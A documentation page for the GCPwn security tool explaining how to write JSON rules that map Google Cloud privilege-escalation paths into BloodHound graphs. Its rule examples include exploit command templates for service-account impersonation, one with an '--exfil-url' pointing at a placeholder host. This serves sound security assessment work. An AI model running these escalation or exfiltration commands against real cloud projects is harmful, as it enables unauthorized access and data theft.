# OpenGraph - Add Your Own Content

Use this page to add custom privilege-escalation or resource-access rules to GCPwn's OpenGraph pipeline.

## Table of Contents

- [Files You Edit](#user-content-files-you-edit)
- [Rule File Format](#user-content-rule-file-format)
- [Add Necessary Permission Mapping](#user-content-add-necessary-permission-mapping)
- [Single-Permission Rule](#user-content-single-permission-rule)
- [Combo Rule (multi-permission + actAs)](#user-content-combo-rule-multi-permission--actas)
- [Resource Scope Tokens](#user-content-resource-scope-tokens)
- [Validation Workflow](#user-content-validation-workflow)

## Files You Edit

| File | Purpose |
| --- | --- |
| `gcpwn/mappings/og_defined_edges.json` | Rule definitions (add rules under a **category → subcategory** key) |
| `gcpwn/mappings/og_permission_to_roles_map.json` | Permission-to-role map — must include every permission your rules use |

If a required permission is missing from `og_permission_to_roles_map.json`, the rule is silently skipped.

## Rule File Format

`og_defined_edges.json` is schema version 5 (`_schema.version` is `"5"`; v5 added the `default_include` and `sa_token_theft_without_actas` rule fields). It has a `_schema` key (documentation only) plus category keys. **Each category uses a three-level structure: `category → subcategory → rule_name`.** The subcategory groups rules by the GCP service they target (e.g. `iam`, `compute`, `gke`).

```json
{
  "_schema": { ... },
  "priv_escalation": {
    "iam": { "CAN_IMPERSONATE_SA": { ... }, "CAN_CREATE_SA_ACCESS_TOKEN": { ... } },
    "compute": { "RESET_COMPUTE_STARTUP_SA": { ... }, ... },
    "YOUR_SUBCATEGORY": { "YOUR_RULE_NAME": { ... } }
  },
  "sensitive_resource_access": {
    "secretmanager": { "CAN_READ_SECRET_DATA": { ... } },
    "YOUR_SUBCATEGORY": { "YOUR_RULE_NAME": { ... } }
  },
  "storage_read_access": { ... },
  "collapsed_role_edges": { ... }
}
```

> **Convention:** add rules under a subcategory object grouped by target service (`iam`, `compute`, `gke`, …), matching how the existing file is organized. The loader also accepts a rule placed directly under the category key (flat layout) — it flattens both layouts transparently — but the service-grouped form keeps the file readable, so prefer it.

Add your rules under `priv_escalation` (SA identity assumption, IAM modification, code-execution paths) or `sensitive_resource_access` (data-read paths such as secrets). Only `priv_escalation` — plus the single `default_include` rule `CAN_READ_SECRET_DATA` — loads by default; everything else in `sensitive_resource_access` and all of `storage_read_access` is opt-in via `--edge-categories` (see [Default Behavior](OpenGraph-Default-Priv-Escalation-Mode#user-content-default-behavior)).

There are two rule shapes: **single-permission** and **combo**.

## Add Necessary Permission Mapping

Before adding a rule, make sure every permission in that rule exists in `og_permission_to_roles_map.json`. If it's missing, generate the mapping:

1. Add missing permissions (one per line) to `scripts/build_predfined_perm_to_role_input.txt`.

2. Run the helper script (needs an authenticated `gcloud` session):

```bash
./scripts/build_predefined_perm_to_roles.sh scripts/build_predfined_perm_to_role_input.txt > perm_to_role_mappings.json
```

3. Merge the new keys into `og_permission_to_roles_map.json`.

## Single-Permission Rule

A single-permission rule fires when one permission is found on a binding in scope. The edge goes directly from the IAM binding node to the target resource node.

**Required / recommended fields:**

| Field | Required | Purpose |
| --- | --- | --- |
| `permissions` | Yes | List with the triggering permission |
| `on` | Yes | Resource scope token this rule fires against (e.g. `project`, `kmscryptokey`) |
| `description` | Recommended | Human-readable edge description |
| `example_command` | Recommended | Example exploit command (shown in edge properties) |

Optional fields (`include_all_only`, `status`, `require_node_sa`, `default_include`, `sa_token_theft_without_actas`) and their full v5 semantics are in the authoritative [JSON Field Reference](OpenGraph-Developer-Reference#user-content-json-field-reference).

**Example:**

```json
"CAN_DISABLE_KMS_KEY": {
  "permissions": ["cloudkms.cryptoKeys.update"],
  "on": "kmscryptokey",
  "description": "Update KMS key configuration — can disable, enable, or rotate a key.",
  "example_command": "gcloud kms keys update {target_resource} --primary-version {version} --project {project_id}"
}
```

How it works: if any discovered binding grants `cloudkms.cryptoKeys.update` at `kmscryptokey` scope (or at a broader scope that inherits down with `--expand-inherited`), OpenGraph emits a `CAN_DISABLE_KMS_KEY` edge from that binding node to each matching `kmscryptokey` resource node.

## Combo Rule (multi-permission + actAs)

A combo rule fires when a principal holds **two** things simultaneously: a triggering permission AND `iam.serviceAccounts.actAs` on a target service account. The final edge lands on the target SA (not on the intermediate resource).

**Required fields:**

| Field | Required | Purpose |
| --- | --- | --- |
| `requires` | Yes | List of permission groups the principal must hold. Each entry: `{permissions: [...], on: "scope-token", status_in: ["STATUS"]}`. `on` and `status_in` are optional. |
| `edge` | Yes | The final edge type emitted (matches the rule's key name) |
| `via` | Yes | `"capability"` — no existing resource required (e.g. create a new Cloud Run service); `"resource"` — matching resource must already exist (e.g. reset a running VM) |
| `act_as` | Yes | The actAs check: always `{"permissions": ["iam.serviceAccounts.actAs"], "on": "service-account"}` |

Optional fields (`capability_resource_type`, `requires_resource_exists`, `same_project_required`, `status`, `description`, `example_command`) and their full v5 semantics are in the authoritative [Combo Field Reference](OpenGraph-Developer-Reference#user-content-combo-field-reference).

**Capability example** (`via: "capability"` — no existing resource needed). This is an **illustrative** rule (not the shipping Cloud Run rule) that demonstrates the optional `capability_resource_type` field:

```json
"CREATE_MYSERVICE_AS_SA": {
  "requires": [
    {
      "permissions": ["myservice.instances.create"],
      "on": "myserviceinstance"
    }
  ],
  "edge": "CREATE_MYSERVICE_AS_SA",
  "via": "capability",
  "act_as": {
    "permissions": ["iam.serviceAccounts.actAs"],
    "on": "service-account"
  },
  "description": "Create a MyService instance bound to the target SA and invoke it to execute code as that SA.",
  "example_command": "modules run exploit_myservice_as_sa --project-id {project_id} --target-sa {target_sa} --invoke --cleanup",
  "capability_resource_type": "myserviceinstance"
}
```

Path shape:
```
user → HAS_COMBO_BINDING → GCPIamMultiBinding → CREATE_MYSERVICE_AS_SA → GCPIamCapability:myserviceinstance@project:X → CREATE_MYSERVICE_AS_SA → service-account:target@project.iam.gserviceaccount.com
```

**Resource example** (`via: "resource"` — a matching resource must already exist). Illustrative rule (same `MYSERVICE` convention), demonstrating `status_in` and `on` on the `requires` group:

```json
"UPDATE_MYSERVICE_AS_SA": {
  "requires": [
    {
      "permissions": ["myservice.instances.update"],
      "on": "myserviceinstance",
      "status_in": ["RUNNING"]
    }
  ],
  "edge": "UPDATE_MYSERVICE_AS_SA",
  "via": "resource",
  "act_as": {
    "permissions": ["iam.serviceAccounts.actAs"],
    "on": "service-account"
  },
  "description": "Update an existing RUNNING MyService instance to execute code as its attached SA.",
  "example_command": "modules run exploit_myservice_as_sa --project-id {project_id} --instance-name {target_resource} --exfil-url https://EXFIL_URL --mode update"
}
```

Path shape (lands on the existing resource node, then on the SA):
```
user → HAS_COMBO_BINDING → GCPIamMultiBinding → UPDATE_MYSERVICE_AS_SA → myserviceinstance:inst-X → UPDATE_MYSERVICE_AS_SA → service-account:target@project.iam.gserviceaccount.com
```

> For the real shipping combo-rule JSON (`RESET_COMPUTE_STARTUP_SA`, `CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA`, …), see the worked examples in the [OpenGraph Developer Reference](OpenGraph-Developer-Reference#user-content-combo-rules--viaresource-updateexisting-paths).

## Resource Scope Tokens

Use these in `on` (single-permission rules and `requires` entries). The most common tokens:

| Token | Resource type |
| --- | --- |
| `org` | Organization |
| `folder` | Folder |
| `project` | Project |
| `service-account` | IAM service account |
| `computeinstance` | Compute Engine VM |
| `bucket` | Cloud Storage bucket |
| `cloudfunction` | Cloud Function |
| `secrets` | Secret Manager secret |
| `kmscryptokey` | KMS crypto key (canonical; `kmskey` is an accepted alias that normalizes to this) |
| `cloudrunservice` | Cloud Run service |
| `k8scluster` | GKE cluster |

<details>
<summary>Full token → resource-type table</summary>

| Token | Resource type |
| --- | --- |
| `org` | Organization |
| `folder` | Folder |
| `project` | Project |
| `computeinstance` | Compute Engine VM |
| `bucket` | Cloud Storage bucket |
| `cloudfunction` | Cloud Function |
| `service-account` | IAM service account |
| `secrets` | Secret Manager secret |
| `kmskeyring` | KMS key ring |
| `kmscryptokey` | KMS crypto key (canonical; `kmskey` is an accepted alias that normalizes to this) |
| `cloudrunservice` | Cloud Run service |
| `cloudrunjob` | Cloud Run job |
| `cloudrunworkerpool` | Cloud Run worker pool |
| `cloudschedulerjob` | Cloud Scheduler job |
| `cloudtasksqueue` | Cloud Tasks queue |
| `composerenv` | Cloud Composer environment |
| `cloudbuildbuild` | Cloud Build build |
| `artifactregistryrepo` | Artifact Registry repository |
| `k8scluster` | GKE cluster |
| `fleetmembership` | GKE Fleet membership |
| `workstation` | Cloud Workstation |
| `apikey` | API key |
| `gitrepolink` | Developer Connect / Git repository link |
| `bigqueryconnection` | BigQuery connection |
| `bigquerydataset` | BigQuery dataset |
| `bigquerytable` | BigQuery table |
| `pubsubtopic` | Pub/Sub topic |
| `pubsubsubscription` | Pub/Sub subscription |
| `cloudsqlinstance` | Cloud SQL instance |
| `spannerinstance` | Cloud Spanner instance |
| `spannerdatabase` | Cloud Spanner database |

</details>

This is a representative list; the authoritative set of tokens is the keys of `RESOURCE_TOKEN_TO_NODE_TYPE` in `gcpwn/modules/opengraph/utilities/helpers/graph/normalization.py`. The resource **node types** these map to are tabulated in [OpenGraph - Node/Edge Tables > Service-specific resource node types](OpenGraph-Node-Edge-Tables#user-content-service-specific-resource-node-types).

## Validation Workflow

1. Add your rule under the appropriate **subcategory** inside the category in `og_defined_edges.json` (e.g. `priv_escalation → yourservice → RULE_NAME`). Creating a new subcategory key is fine; the pipeline picks up any subcategory under the category.
2. Ensure every permission in the rule exists in `og_permission_to_roles_map.json`.
3. Rebuild OpenGraph:

```bash
modules run process_og_gcpwn_data --expand-inherited --reset --out Bloodhound_Output
```

4. Import into BloodHound CE and verify:
   - Edge kind exists and has the right name.
   - Path shape matches the intended rule pattern.
   - Scope and status filters work as expected (test with a known binding).

> **Note:** a rule you add under `sensitive_resource_access` (other than `CAN_READ_SECRET_DATA`) or under `storage_read_access` will **not** appear in the default build — only `priv_escalation` loads by default. Rerun with `--edge-categories <category>` (or `--edge-categories all`) to include it, otherwise your new edge will look like it never fired.
